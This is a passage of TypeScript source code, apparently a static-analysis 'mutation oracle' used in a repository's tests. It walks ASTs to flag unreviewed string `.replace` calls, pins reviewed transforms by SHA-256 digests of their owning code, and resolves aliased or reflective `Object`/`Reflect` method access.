  const returnOwnerStatement = ownerBody.statements[3];
  if (
    ownerBody.statements.length !== 4 ||
    releaseYmlStatement === undefined ||
    matchStatement === undefined ||
    matchGuard === undefined ||
    returnOwnerStatement === undefined ||
    returnOwnerStatement !== mapCall.parent
  ) {
    return false;
  }
  const releaseYmlDeclaration = directBindingDeclaration(releaseYmlStatement, "releaseYml");
  const matchDeclaration = directBindingDeclaration(matchStatement, "m");
  const releaseYmlInitializer = releaseYmlDeclaration?.initializer;
  const readCall =
    releaseYmlInitializer !== undefined && ts.isAwaitExpression(releaseYmlInitializer)
      ? releaseYmlInitializer.expression
      : null;
  const matchInitializer = matchDeclaration?.initializer;
  if (
    readCall === null ||
    !ts.isCallExpression(readCall) ||
    readCall.arguments.length !== 1 ||
    !ts.isIdentifier(readCall.expression) ||
    readCall.expression.text !== "read" ||
    !ts.isStringLiteral(readCall.arguments[0]) ||
    readCall.arguments[0].text !== ".github/workflows/release.yml" ||
    matchInitializer === undefined ||
    !ts.isCallExpression(matchInitializer) ||
    matchInitializer.arguments.length !== 1 ||
    !ts.isIdentifier(matchInitializer.arguments[0]) ||
    matchInitializer.arguments[0].text !== "releaseYml" ||
    !ts.isPropertyAccessExpression(matchInitializer.expression) ||
    matchInitializer.expression.name.text !== "exec" ||
    !ts.isRegularExpressionLiteral(matchInitializer.expression.expression) ||
    matchInitializer.expression.expression.getText() !== '/REQUIRED="([^"]+)"/' ||
    !ts.isIfStatement(matchGuard) ||
    matchGuard.elseStatement !== undefined ||
    !ts.isPrefixUnaryExpression(matchGuard.expression) ||
    matchGuard.expression.operator !== ts.SyntaxKind.ExclamationToken ||
    !ts.isIdentifier(matchGuard.expression.operand) ||
    matchGuard.expression.operand.text !== "m" ||
    !ts.isThrowStatement(matchGuard.thenStatement) ||
    identifierCount(ownerBody, "releaseYml") !== 2 ||
    identifierCount(ownerBody, "m") !== 3
  ) {
    return false;
  }
  if (
    !ts.isFunctionDeclaration(owner) ||
    owner.body !== ownerBody ||
    owner.name?.text !== "requiredCiGates" ||
    owner.parameters.length !== 0 ||
    !isDirectReachableStatement(releaseYmlStatement, ownerBody) ||
    !isDirectReachableStatement(matchStatement, ownerBody) ||
    !isDirectReachableStatement(matchGuard, ownerBody) ||
    !isDirectReachableStatement(returnOwnerStatement, ownerBody) ||
    !ts.isBlock(owner.parent) ||
    !isDirectReachableStatement(owner, owner.parent)
  ) {
    return false;
  }
  return isExactDirectDescribeBlock(
    owner.parent,
    "docs/code consistency — AI-agent text surfaces + AGENTS.md numeric claims"
  );
}

/** Bind each reviewed tuple to its exact live owner and consumer. */
function hasExactReviewedTransformOwner(
  id: ReviewedOrdinaryTransformId,
  declaration: ts.VariableDeclaration,
  sourceFile: ts.SourceFile
): boolean {
  if (id === "pdf OCR quote normalization" || id === "pdf OCR whitespace normalization") {
    return hasExactPdfNormalizationOwner(id, declaration, sourceFile);
  }
  if (id === "lifecycle whitespace normalization") return hasExactLifecycleNormalizationOwner(declaration);
  return hasExactGateUnescapeOwner(declaration);
}

/** Return the leftmost identifier that owns one fluent receiver expression. */
function expressionReceiverRoot(expression: ts.Expression): string | null {
  const current = unwrapStaticExpression(expression);
  if (ts.isIdentifier(current)) return current.text;
  if (ts.isCallExpression(current)) return expressionReceiverRoot(current.expression);
  if (ts.isPropertyAccessExpression(current) || ts.isElementAccessExpression(current)) {
    return expressionReceiverRoot(current.expression);
  }
  return null;
}

interface OrdinaryTransformOwner {
  readonly id: string;
  readonly node: ts.FunctionLikeDeclaration;
}

/** Bind a reviewed ordinary transform to one named helper or exact test case. */
function ordinaryTransformOwner(node: ts.Node): OrdinaryTransformOwner | null {
  let current: ts.Node | undefined = node;
  while (current !== undefined) {
    if (ts.isFunctionDeclaration(current) && current.name !== undefined) {
      return { id: `function:${current.name.text}`, node: current };
    }
    if (ts.isMethodDeclaration(current) && ts.isIdentifier(current.name)) {
      return { id: `function:${current.name.text}`, node: current };
    }
    if (ts.isArrowFunction(current) || ts.isFunctionExpression(current)) {
      if (ts.isVariableDeclaration(current.parent) && ts.isIdentifier(current.parent.name)) {
        return { id: `function:${current.parent.name.text}`, node: current };
      }
      const call = current.parent;
      if (ts.isCallExpression(call) && call.arguments.includes(current)) {
        const root = expressionReceiverRoot(call.expression);
        const title = call.arguments[0];
        if ((root === "it" || root === "test") && title !== undefined && ts.isStringLiteralLike(title)) {
          return { id: `test:${title.text}`, node: current };
        }
      }
    }
    current = current.parent;
  }
  return null;
}

interface OrdinaryTransformOwnerSite {
  readonly accessStart: number;
  readonly callStart: number;
  readonly owner: string;
}

/** Return semantic owners and physical spans for replace-spelled accesses in one causal fixture. */
function ordinaryTransformOwnerSites(source: string): OrdinaryTransformOwnerSite[] {
  const sourceFile = ts.createSourceFile(
    "ordinary-transform-owner-fixture.ts",
    source,
    ts.ScriptTarget.Latest,
    true,
    ts.ScriptKind.TS
  );
  const sites: OrdinaryTransformOwnerSite[] = [];
  function visit(node: ts.Node): void {
    if (ts.isPropertyAccessExpression(node) && (node.name.text === "replace" || node.name.text === "replaceAll")) {
      const call = node.parent;
      if (ts.isCallExpression(call) && call.expression === node) {
        sites.push({
          accessStart: node.name.getStart(sourceFile),
          callStart: call.getStart(sourceFile),
          owner: ordinaryTransformOwner(node)?.id ?? "<unowned>"
        });
      }
    }
    ts.forEachChild(node, visit);
  }
  visit(sourceFile);
  return sites;
}

/** Freeze one owner by semantic label, physical site, and complete AST text. */
function sourceOwnerSha256(id: string, node: ts.Node, sourceFile: ts.SourceFile): string {
  return sha256Text(
    JSON.stringify({
      id,
      source: ts.isSourceFile(node) ? node.getFullText() : node.getText(sourceFile),
      start: node.getStart(sourceFile)
    })
  );
}

function ordinaryTransformOwnerSha256(owner: OrdinaryTransformOwner, sourceFile: ts.SourceFile): string {
  return sourceOwnerSha256(owner.id, sourceFile, sourceFile);
}

interface MutationHelperCallOwner {
  readonly id: string;
  readonly node: ts.Node;
}

/** Return the nearest executable owner for one exact mutation-helper call. */
function mutationHelperCallOwner(node: ts.Node): MutationHelperCallOwner {
  let current: ts.Node | undefined = node;
  let nearestStatement: ts.Statement | null = null;
  while (current !== undefined) {
    if (ts.isStatement(current) && nearestStatement === null) nearestStatement = current;
    if (ts.isFunctionDeclaration(current) && current.name !== undefined) {
      return { id: `function:${current.name.text}`, node: current };
    }
    if (ts.isMethodDeclaration(current) && ts.isIdentifier(current.name)) {
      return { id: `function:${current.name.text}`, node: current };
    }
    if (ts.isArrowFunction(current) || ts.isFunctionExpression(current)) {
      if (ts.isVariableDeclaration(current.parent) && ts.isIdentifier(current.parent.name)) {
        return { id: `function:${current.parent.name.text}`, node: current };
      }
      const call = current.parent;
      if (ts.isCallExpression(call) && call.arguments.includes(current)) {
        const root = expressionReceiverRoot(call.expression) ?? "call";
        const title = call.arguments.find((argument) => ts.isStringLiteralLike(argument));
        return {
          id: title !== undefined && ts.isStringLiteralLike(title) ? `${root}:${title.text}` : `callback:${root}`,
          node: current
        };
      }
      return { id: "anonymous-function", node: current };
    }
    current = current.parent;
  }
  return { id: "source-statement", node: nearestStatement ?? node.getSourceFile() };
}

/** Return the complete top-level executable statement that contains one call. */
function topLevelExecutableOwner(node: ts.Node, sourceFile: ts.SourceFile): ts.Node {
  let current = node;
  while (current.parent !== undefined && current.parent !== sourceFile) current = current.parent;
  return current.parent === sourceFile ? current : sourceFile;
}

/** Reject obvious dead-code relocation from a reviewed call through its source root. */
function isObviouslyReachableWithinSource(node: ts.Node, sourceFile: ts.SourceFile): boolean {
  let current = node;
  while (current !== sourceFile) {
    const parent = current.parent;
    if (parent === undefined) return false;
    if ((ts.isBlock(parent) || ts.isSourceFile(parent)) && ts.isStatement(current)) {
      if (!isDirectReachableStatement(current, parent)) return false;
    }
    if (ts.isIfStatement(parent)) {
      if (current === parent.thenStatement && isLiteralBoolean(parent.expression, false)) return false;
      if (current === parent.elseStatement && isLiteralBoolean(parent.expression, true)) return false;
    }
    if (ts.isConditionalExpression(parent)) {
      if (current === parent.whenTrue && isLiteralBoolean(parent.condition, false)) return false;
      if (current === parent.whenFalse && isLiteralBoolean(parent.condition, true)) return false;
    }
    if (ts.isWhileStatement(parent) && current === parent.statement && isLiteralBoolean(parent.expression, false)) {
      return false;
    }
    if (
      ts.isForStatement(parent) &&
      current === parent.statement &&
      parent.condition !== undefined &&
      isLiteralBoolean(parent.condition, false)
    ) {
      return false;
    }
    current = parent;
  }
  return true;
}

/** Recognize each reviewed non-mutation transform by exact file and AST identity. */
/**
 * Reviewed transforms whose frozen OWNER sha no longer matches the file, with
 * the COMPUTED value attached.
 *
 * These digests come from the parsed AST, so on a machine without the
 * `typescript` package the only place the new value exists is the failing CI
 * run. Reported next to the bare "unclassified raw .replace" problem, which on
 * its own tells an editor that a pin moved but not what it must become.
 *
 * Scoped PER INVOCATION and to the file under analysis: this oracle is also
 * driven against deliberately mutated negative-control fixtures, and a global
 * sink would file their expected mismatch as a real file's drift — reporting
 * two contradictory values for one pin.
 */
const REVIEWED_OWNER_SHA_DRIFT = new Set<string>();

function reviewedOrdinaryTransformId(
  filename: string,
  node: ts.PropertyAccessExpression,
  sourceFile: ts.SourceFile
): ReviewedOrdinaryTransformId | null {
  if (node.name.text !== "replace" && node.name.text !== "replaceAll") return null;
  const call = node.parent;
  if (!ts.isCallExpression(call) || call.expression !== node || call.arguments.length !== 2) return null;
  const pattern = call.arguments[0];
  const replacement = call.arguments[1];
  const receiverRoot = expressionReceiverRoot(node.expression);
  const owner = ordinaryTransformOwner(call);
  if (pattern === undefined || replacement === undefined || receiverRoot === null) return null;

  const reviewed = REVIEWED_ORDINARY_TRANSFORMS.find(
    (candidate) =>
      candidate.filename === filename &&
      candidate.method === node.name.text &&
      owner !== null &&
      candidate.owner === owner.id &&
      EXPECTED_REVIEWED_ORDINARY_OWNER_SHA256.get(candidate.id) === ordinaryTransformOwnerSha256(owner, sourceFile) &&
      isObviouslyReachableWithinSource(call, sourceFile) &&
      candidate.receiverRoot === receiverRoot &&
      candidate.pattern === pattern.getText(sourceFile) &&
      candidate.replacement === replacement.getText(sourceFile)
  );
  if (reviewed === undefined) {
    // Report WHICH pin moved and WHAT it must become. Without this the failure
    // reads as a bare "unclassified raw .replace access", and the computed
    // digest — obtainable only from a parsed AST — is unrecoverable locally.
    const byOwner = REVIEWED_ORDINARY_TRANSFORMS.find(
      (candidate) =>
        candidate.filename === filename &&
        candidate.method === node.name.text &&
        owner !== null &&
        candidate.owner === owner.id
    );
    if (byOwner !== undefined && owner !== null) {
      const expected = EXPECTED_REVIEWED_ORDINARY_OWNER_SHA256.get(byOwner.id);
      const computed = ordinaryTransformOwnerSha256(owner, sourceFile);
      if (expected !== computed) {
        REVIEWED_OWNER_SHA_DRIFT.add(
          `${filename} ${byOwner.id} owner sha drifted; expected ${expected ?? "(unpinned)"}, computed ${computed}`
        );
      }
    }
    return null;
  }
  if (filename !== "docs-consistency.test.ts") return reviewed.id;

  const declaration = call.parent;
  if (
    !("binding" in reviewed) ||
    !ts.isVariableDeclaration(declaration) ||
    declaration.initializer !== call ||
    !ts.isIdentifier(declaration.name) ||
    declaration.name.text !== reviewed.binding ||
    !hasExactReviewedTransformOwner(reviewed.id, declaration, sourceFile)
  ) {
    return null;
  }
  return reviewed.id;
}

type ForbiddenReplaceMethod = "replace" | "replaceAll";

interface StaticStringResolution {
  readonly hasUnknown: boolean;
  readonly values: ReadonlySet<string>;
}

interface ComputedMethodResolver {
  readonly resolve: (expression: ts.Expression | undefined) => StaticStringResolution;
}

/** True when a symbol has at least one declaration that survives TypeScript emit. */
function symbolHasRuntimeValueBinding(symbol: ts.Symbol): boolean {
  return (symbol.declarations ?? []).some((declaration) => {
    if (
      ts.isInterfaceDeclaration(declaration) ||
      ts.isTypeAliasDeclaration(declaration) ||
      ts.isTypeParameterDeclaration(declaration)
    ) {
      return false;
    }
    let current: ts.Node | undefined = declaration;
    while (current !== undefined && !ts.isSourceFile(current)) {
      if (
        ts.canHaveModifiers(current) &&
        ts.getModifiers(current)?.some((modifier) => modifier.kind === ts.SyntaxKind.DeclareKeyword)
      ) {
        return false;
      }
      if (ts.isImportSpecifier(current) && current.isTypeOnly) return false;
      if (ts.isImportClause(current) && current.isTypeOnly) return false;
      if (ts.isImportEqualsDeclaration(current) && current.isTypeOnly) return false;
      current = current.parent;
    }
    return !declaration.getSourceFile().isDeclarationFile;
  });
}

/** Find the visible runtime binding even for intrinsic-spelled identifiers such as globalThis. */
function runtimeValueSymbolAt(checker: ts.TypeChecker, identifier: ts.Identifier): ts.Symbol | undefined {
  const direct = ts.isShorthandPropertyAssignment(identifier.parent)
    ? checker.getShorthandAssignmentValueSymbol(identifier.parent)
    : checker.getSymbolAtLocation(identifier);
  if (direct !== undefined && symbolHasRuntimeValueBinding(direct)) return direct;
  return checker
    .getSymbolsInScope(identifier, ts.SymbolFlags.Value)
    .find((candidate) => candidate.getName() === identifier.text && symbolHasRuntimeValueBinding(candidate));
}

/** True when a script-level lexical declaration shadows an intrinsic-spelled global. */
function hasTopLevelLexicalValueBinding(sourceFile: ts.SourceFile, name: string): boolean {
  const bindingContains = (binding: ts.BindingName): boolean =>
    ts.isIdentifier(binding)
      ? binding.text === name
      : binding.elements.some((element) => !ts.isOmittedExpression(element) && bindingContains(element.name));
  const isDeclared = (node: ts.Node): boolean =>
    ts.canHaveModifiers(node) &&
    (ts.getModifiers(node)?.some((modifier) => modifier.kind === ts.SyntaxKind.DeclareKeyword) ?? false);

  return sourceFile.statements.some((statement) => {
    if (
      ts.isVariableStatement(statement) &&
      !isDeclared(statement) &&
      (statement.declarationList.flags & ts.NodeFlags.BlockScoped) !== 0
    ) {
      return statement.declarationList.declarations.some((declaration) => bindingContains(declaration.name));
    }
    return ts.isClassDeclaration(statement) && !isDeclared(statement) && statement.name?.text === name;
  });
}

/**
 * Resolve computed-property strings by lexical symbol identity.
 * Only one direct `const` initializer is followed, so a same-spelled shadow or
 * mutable binding cannot contaminate an unrelated scope.
 */
function computedMethodResolver(checker: ts.TypeChecker): ComputedMethodResolver {
  const unknownResolution = (): StaticStringResolution => ({ hasUnknown: true, values: new Set() });
  const knownResolution = (value: string): StaticStringResolution => ({ hasUnknown: false, values: new Set([value]) });
  const mergeResolutions = (...resolutions: readonly StaticStringResolution[]): StaticStringResolution => ({
    hasUnknown: resolutions.some((resolution) => resolution.hasUnknown),
    values: new Set(resolutions.flatMap((resolution) => [...resolution.values]))
  });

  function resolve(
    expression: ts.Expression | undefined,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): StaticStringResolution {
    if (expression === undefined) return unknownResolution();
    const current = unwrapStaticExpression(expression);
    const literal = staticStringExpressionText(current);
    if (literal !== null) return knownResolution(literal);
    if (ts.isNumericLiteral(current)) return knownResolution(current.text);
    if (ts.isPropertyAccessExpression(current) || ts.isElementAccessExpression(current)) {
      const owner = unwrapStaticExpression(current.expression);
      const ownerSymbol = ts.isIdentifier(owner) ? runtimeValueSymbolAt(checker, owner) : undefined;
      const member = ts.isPropertyAccessExpression(current)
        ? current.name.text
        : staticStringExpressionText(current.argumentExpression ?? current);
      if (ts.isIdentifier(owner) && owner.text === "Symbol" && ownerSymbol === undefined && member === "iterator") {
        return knownResolution("@@Symbol.iterator");
      }
    }
    if (ts.isConditionalExpression(current)) {
      return mergeResolutions(resolve(current.whenTrue, resolving), resolve(current.whenFalse, resolving));
    }
    if (!ts.isIdentifier(current)) return unknownResolution();
    const symbol = checker.getSymbolAtLocation(current);
    if (symbol === undefined || resolving.has(symbol)) return unknownResolution();
    const declarations = symbol.declarations ?? [];
    if (declarations.length !== 1) return unknownResolution();
    const declaration = declarations[0];
    if (
      declaration === undefined ||
      !ts.isVariableDeclaration(declaration) ||
      !ts.isIdentifier(declaration.name) ||
      declaration.initializer === undefined ||
      !ts.isVariableDeclarationList(declaration.parent) ||
      (declaration.parent.flags & ts.NodeFlags.Const) === 0
    ) {
      return unknownResolution();
    }
    return resolve(declaration.initializer, new Set([...resolving, symbol]));
  }
  return { resolve };
}

/** Resolve a computed property only when its spelling or const alias is statically reviewed. */
function computedMethodText(
  expression: ts.Expression | undefined,
  resolver: ComputedMethodResolver
): ForbiddenReplaceMethod | null {
  const resolution = resolver.resolve(expression);
  if (resolution.values.has("replace")) return "replace";
  return resolution.values.has("replaceAll") ? "replaceAll" : null;
}

/** A known-safe computed string is not dynamic merely because it is not a replace spelling. */
function isUnresolvedComputedMethod(expression: ts.Expression | undefined, resolver: ComputedMethodResolver): boolean {
  return resolver.resolve(expression).hasUnknown;
}

/** Assignment forms whose result can preserve a direct aliased value. */
function isAliasAssignmentToken(kind: ts.SyntaxKind): boolean {
  return (
    kind === ts.SyntaxKind.EqualsToken ||
    kind === ts.SyntaxKind.AmpersandAmpersandEqualsToken ||
    kind === ts.SyntaxKind.BarBarEqualsToken ||
    kind === ts.SyntaxKind.QuestionQuestionEqualsToken
  );
}

/** Logical binary forms whose runtime result is one of their two operands. */
function isLogicalValueToken(kind: ts.SyntaxKind): boolean {
  return (
    kind === ts.SyntaxKind.AmpersandAmpersandToken ||
    kind === ts.SyntaxKind.BarBarToken ||
    kind === ts.SyntaxKind.QuestionQuestionToken
  );
}

interface FlatAssignmentTarget {
  readonly fallback?: ts.Expression;
  readonly target: ts.Identifier;
}

/** Resolve the identifier and optional default written by one flat assignment-pattern property. */
function flatAssignmentTarget(expression: ts.Expression): FlatAssignmentTarget | null {
  const current = unwrapStaticExpression(expression);
  if (ts.isIdentifier(current)) return { target: current };
  if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
    const target = unwrapStaticExpression(current.left);
    return ts.isIdentifier(target) ? { fallback: current.right, target } : null;
  }
  return null;
}

/** Dynamic computed callees are fail-closed because replace/replaceAll cannot be excluded. */
function isDynamicComputedMethodUse(node: ts.ElementAccessExpression): boolean {
  const parent = node.parent;
  if (ts.isCallExpression(parent) && parent.expression === node) return true;
  if (ts.isTaggedTemplateExpression(parent) && parent.tag === node) return true;
  return (
    ts.isPropertyAccessExpression(parent) &&
    parent.expression === node &&
    (parent.name.text === "call" || parent.name.text === "apply" || parent.name.text === "bind")
  );
}

interface BoundOracleSource {
  readonly checker: ts.TypeChecker;
  readonly sourceFile: ts.SourceFile;
}

/** Bind one candidate without resolving imports or loading the standard library. */
function bindOracleSource(filename: string, source: string): BoundOracleSource {
  const virtualFilename = `/__repository_mutation_oracle__/${filename}`;
  const options: ts.CompilerOptions = {
    module: ts.ModuleKind.ESNext,
    noLib: true,
    noResolve: true,
    target: ts.ScriptTarget.Latest
  };
  const candidate = ts.createSourceFile(virtualFilename, source, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  const host = ts.createCompilerHost(options, true);
  host.fileExists = (requested) => requested === virtualFilename;
  host.getSourceFile = (requested) => (requested === virtualFilename ? candidate : undefined);
  host.readFile = (requested) => (requested === virtualFilename ? source : undefined);
  const program = ts.createProgram({ host, options, rootNames: [virtualFilename] });
  const sourceFile = program.getSourceFile(virtualFilename);
  if (sourceFile === undefined) throw new Error(`repository mutation oracle could not bind ${filename}`);
  return { checker: program.getTypeChecker(), sourceFile };
}

type BuiltinObjectKind = "Object" | "Reflect";
type ReflectiveGetterKind = "object.descriptor" | "reflect.descriptor" | "reflect.get";
type ReflectiveOperationKind =
  | ReflectiveGetterKind
  | "object.assign"
  | "object.define"
  | "object.definePlural"
  | "object.fromEntries"
  | "reflect.apply"
  | "reflect.define"
  | "reflect.set";

interface ReflectiveOperationResolver {
  readonly resolve: (expression: ts.Expression) => ReadonlySet<ReflectiveOperationKind>;
}

/**
 * Resolve unshadowed reflective built-ins and lexical aliases by exact symbol identity.
 * Every direct assignment source of a mutable identifier is unioned conservatively,
 * including destructive/property-construction operations used by both raw-method
 * and exact-helper surface oracles.
 */
function reflectiveOperationResolver(
  sourceFile: ts.SourceFile,
  checker: ts.TypeChecker,
  stringResolver: ComputedMethodResolver
): ReflectiveOperationResolver {
  const assignmentSources = new Map<ts.Symbol, ts.Expression[]>();
  const destructuringAssignmentSources = new Map<
    ts.Symbol,
    Array<{ readonly name: ts.PropertyName; readonly owner: ts.Expression }>
  >();
  const variableSourceCache = new Map<ts.Symbol, readonly ts.Expression[]>();

  function collectAssignmentSources(node: ts.Node): void {
    if (ts.isBinaryExpression(node) && isAliasAssignmentToken(node.operatorToken.kind)) {
      const left = unwrapStaticExpression(node.left);
      if (ts.isIdentifier(left)) {
        const symbol = checker.getSymbolAtLocation(left);
        if (symbol !== undefined) {
          const sources = assignmentSources.get(symbol) ?? [];
          sources.push(node.right);
          assignmentSources.set(symbol, sources);
        }
      } else if (node.operatorToken.kind === ts.SyntaxKind.EqualsToken && ts.isObjectLiteralExpression(left)) {
        for (const property of left.properties) {
          let target: ts.Identifier | null = null;
          let targetSymbol: ts.Symbol | undefined;
          let fallback: ts.Expression | undefined;
          if (ts.isShorthandPropertyAssignment(property)) {
            target = property.name;
            targetSymbol =
              checker.getShorthandAssignmentValueSymbol(property) ?? checker.getSymbolAtLocation(property.name);
            fallback = property.objectAssignmentInitializer;
          } else if (ts.isPropertyAssignment(property)) {
            const assignmentTarget = flatAssignmentTarget(property.initializer);
            target = assignmentTarget?.target ?? null;
            targetSymbol = target === null ? undefined : checker.getSymbolAtLocation(target);
            fallback = assignmentTarget?.fallback;
          }
          if (target === null) continue;
          const symbol = targetSymbol;
          if (symbol === undefined) continue;
          if (fallback !== undefined) {
            const sources = assignmentSources.get(symbol) ?? [];
            sources.push(fallback);
            assignmentSources.set(symbol, sources);
          }
          const sources = destructuringAssignmentSources.get(symbol) ?? [];
          sources.push({ name: property.name, owner: node.right });
          destructuringAssignmentSources.set(symbol, sources);
        }
      }
    }
    ts.forEachChild(node, collectAssignmentSources);
  }
  collectAssignmentSources(sourceFile);

  function variableValueSources(symbol: ts.Symbol): readonly ts.Expression[] {
    const cached = variableSourceCache.get(symbol);
    if (cached !== undefined) return cached;
    const declarations = symbol.declarations ?? [];
    if (declarations.length !== 1) return [];
    const declaration = declarations[0];
    if (declaration === undefined || !ts.isVariableDeclaration(declaration) || !ts.isIdentifier(declaration.name)) {
      return [];
    }
    const sources: ts.Expression[] = [];
    if (declaration.initializer !== undefined) sources.push(declaration.initializer);
    sources.push(...(assignmentSources.get(symbol) ?? []));
    variableSourceCache.set(symbol, sources);
    return sources;
  }

  function accessNames(node: ts.PropertyAccessExpression | ts.ElementAccessExpression): StaticStringResolution {
    return ts.isPropertyAccessExpression(node)
      ? { hasUnknown: false, values: new Set([node.name.text]) }
      : stringResolver.resolve(node.argumentExpression);
  }

  function ownerKinds(
    expression: ts.Expression,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): ReadonlySet<BuiltinObjectKind> {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return new Set([...ownerKinds(current.whenTrue, resolving), ...ownerKinds(current.whenFalse, resolving)]);
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result === undefined ? new Set() : ownerKinds(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return ownerKinds(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return new Set([...ownerKinds(current.left, resolving), ...ownerKinds(current.right, resolving)]);
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      if (current.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
        return ownerKinds(current.right, resolving);
      }
      return new Set([...ownerKinds(current.left, resolving), ...ownerKinds(current.right, resolving)]);
    }
    if (ts.isIdentifier(current)) {
      const runtimeSymbol = runtimeValueSymbolAt(checker, current);
      if (runtimeSymbol === undefined && (current.text === "Object" || current.text === "Reflect")) {
        return new Set<BuiltinObjectKind>([current.text]);
      }
      const symbol = runtimeSymbol ?? checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return new Set();
      const nextResolving = new Set([...resolving, symbol]);
      return new Set(variableValueSources(symbol).flatMap((source) => [...ownerKinds(source, nextResolving)]));
    }
    if (ts.isPropertyAccessExpression(current) || ts.isElementAccessExpression(current)) {
      const owner = unwrapStaticExpression(current.expression);
      const ownerSymbol = ts.isIdentifier(owner) ? runtimeValueSymbolAt(checker, owner) : undefined;
      const ownerHasRuntimeBinding =
        ownerSymbol !== undefined || (ts.isIdentifier(owner) && hasTopLevelLexicalValueBinding(sourceFile, owner.text));
      if (!ts.isIdentifier(owner) || owner.text !== "globalThis" || ownerHasRuntimeBinding) {
        return new Set();
      }
      const names = accessNames(current).values;
      return new Set([...names].filter((name): name is BuiltinObjectKind => name === "Object" || name === "Reflect"));
    }
    return new Set();
  }

  function operationsFor(
    owners: ReadonlySet<BuiltinObjectKind>,
    names: ReadonlySet<string>
  ): ReadonlySet<ReflectiveOperationKind> {
    const operations = new Set<ReflectiveOperationKind>();
    for (const owner of owners) {
      for (const name of names) {
        if (owner === "Reflect" && name === "get") operations.add("reflect.get");
        if (owner === "Reflect" && name === "getOwnPropertyDescriptor") operations.add("reflect.descriptor");
        if (owner === "Reflect" && name === "apply") operations.add("reflect.apply");
        if (owner === "Reflect" && name === "defineProperty") operations.add("reflect.define");
        if (owner === "Reflect" && name === "set") operations.add("reflect.set");
        if (owner === "Object" && name === "assign") operations.add("object.assign");
        if (owner === "Object" && name === "defineProperty") operations.add("object.define");
        if (owner === "Object" && name === "defineProperties") operations.add("object.definePlural");
        if (owner === "Object" && name === "fromEntries") operations.add("object.fromEntries");
        if (owner === "Object" && name === "getOwnPropertyDescriptor") operations.add("object.descriptor");
      }
    }
    return operations;
  }

  function destructuringAssignmentOperations(
    symbol: ts.Symbol,
    resolving: ReadonlySet<ts.Symbol>
  ): ReadonlySet<ReflectiveOperationKind> {
    const operations = new Set<ReflectiveOperationKind>();
    for (const assignment of destructuringAssignmentSources.get(symbol) ?? []) {
      const names = ts.isComputedPropertyName(assignment.name)
        ? stringResolver.resolve(assignment.name.expression).values
        : new Set([staticPropertyText(assignment.name) ?? ""]);
      for (const operation of operationsFor(ownerKinds(assignment.owner, resolving), names)) {
        operations.add(operation);
      }
    }
    return operations;
  }

  function bindingElementOperations(
    declaration: ts.BindingElement,
    resolving: ReadonlySet<ts.Symbol>
  ): ReadonlySet<ReflectiveOperationKind> {
    if (!ts.isObjectBindingPattern(declaration.parent)) return new Set();
    const variableDeclaration = declaration.parent.parent;
    if (
      !ts.isVariableDeclaration(variableDeclaration) ||
      variableDeclaration.initializer === undefined ||
      !ts.isVariableDeclarationList(variableDeclaration.parent)
    ) {
      return new Set();
    }
    const names =
      declaration.propertyName !== undefined && ts.isComputedPropertyName(declaration.propertyName)
        ? stringResolver.resolve(declaration.propertyName.expression).values
        : new Set([staticPropertyText(declaration.propertyName ?? declaration.name) ?? ""]);
    return new Set([
      ...operationsFor(ownerKinds(variableDeclaration.initializer, resolving), names),
      ...(declaration.initializer === undefined ? [] : resolve(declaration.initializer, resolving))
    ]);
  }

  function resolve(
    expression: ts.Expression,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): ReadonlySet<ReflectiveOperationKind> {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return new Set([...resolve(current.whenTrue, resolving), ...resolve(current.whenFalse, resolving)]);
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result === undefined ? new Set() : resolve(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return resolve(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return new Set([...resolve(current.left, resolving), ...resolve(current.right, resolving)]);
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      if (current.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
        return resolve(current.right, resolving);
      }
      return new Set([...resolve(current.left, resolving), ...resolve(current.right, resolving)]);
    }
    if (ts.isCallExpression(current)) {
      const callee = unwrapStaticExpression(current.expression);
      if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
        const invocationNames = ts.isPropertyAccessExpression(callee)
          ? new Set([callee.name.text])
          : stringResolver.resolve(callee.argumentExpression).values;
        if (invocationNames.has("bind") && current.arguments.length <= 1) {
          return resolve(callee.expression, resolving);
        }
      }
      return new Set();
    }
    if (ts.isPropertyAccessExpression(current) || ts.isElementAccessExpression(current)) {
      return operationsFor(ownerKinds(current.expression), accessNames(current).values);
    }
    if (!ts.isIdentifier(current)) return new Set();
    const symbol = checker.getSymbolAtLocation(current);
    if (symbol === undefined || resolving.has(symbol)) return new Set();
    const declarations = symbol.declarations ?? [];
    if (declarations.length !== 1) return new Set();
    const declaration = declarations[0];
    if (declaration === undefined) return new Set();
    const nextResolving = new Set([...resolving, symbol]);
    const assignedByDestructuring = destructuringAssignmentOperations(symbol, nextResolving);
    if (ts.isBindingElement(declaration)) {
      return new Set([
        ...bindingElementOperations(declaration, nextResolving),
        ...(assignmentSources.get(symbol) ?? []).flatMap((source) => [...resolve(source, nextResolving)]),
        ...assignedByDestructuring
      ]);
    }
    return new Set([
      ...variableValueSources(symbol).flatMap((source) => [...resolve(source, nextResolving)]),
      ...assignedByDestructuring
    ]);
  }

  return { resolve };
}

interface ReflectiveAcquisition {
  readonly getters: ReadonlySet<ReflectiveGetterKind>;
  readonly key: StaticStringResolution;
}

/** Resolve the getter identity and property-key possibilities of one reflective acquisition. */
function reflectiveAcquisition(
  node: ts.CallExpression,
  operationResolver: ReflectiveOperationResolver,
  stringResolver: ComputedMethodResolver
